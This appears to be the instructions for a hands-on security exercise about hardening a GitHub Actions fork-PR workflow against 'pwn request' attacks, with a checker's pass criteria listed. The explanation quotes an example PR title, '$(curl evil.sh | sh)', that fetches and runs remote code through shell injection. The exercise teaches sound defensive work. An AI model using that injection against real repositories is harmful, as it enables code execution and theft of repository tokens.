# Make the fork-PR workflow safe

`/lab` is the Example App's repo (`app/`), open to pull requests from forks. Its workflow, `.github/workflows/pr.yml`, runs on `pull_request_target` so that it can comment on fork PRs: it checks out the PR's head commit, echoes the PR title, runs the unit tests, then posts `Tests: success` or `Tests: failure` on the PR with `gh pr comment`.

That is the "pwn request". `pull_request_target` runs with the base repo's secrets and a token that can write, and this workflow runs a stranger's code with them: a fork can change `app/test_app.py` to steal the token. And a PR titled `$(curl evil.sh | sh)` runs as part of the echo.

Split it into an untrusted half and a privileged half:

- `pr.yml` runs the PR's code on `pull_request`, with a read-only token, and uploads the PR number and the test outcome as an artifact
- `pr-comment.yml` (empty now) runs on `workflow_run` after the `PR` workflow completes, downloads that run's artifact, and posts the comment with `gh pr comment`; it never checks out or runs the PR's code
- the PR title reaches the shell through `env:`, never inline in `run:`

Nothing here runs on GitHub: the check reads your workflows and never runs them. It passes when:

- actionlint reports no problems (it flags untrusted values inline in `run:`)
- the workflow that runs the tests runs on `pull_request`, not `pull_request_target` or `workflow_run`, and none of its jobs can write anything
- nothing on `pull_request_target` or `workflow_run` checks out the PR's head
- the `gh pr comment` step is in a workflow on `workflow_run`, whose job can write `pull-requests` and nothing else
- that job downloads the artifact with `actions/download-artifact`, the triggering run's id and a `github-token`, and has `actions: read`; `pr.yml` uploads it
- no `run:` contains the PR title, body or branch name inside `${{ }}`

Run `actionlint` in the terminal to lint both workflows, then press **Check**.
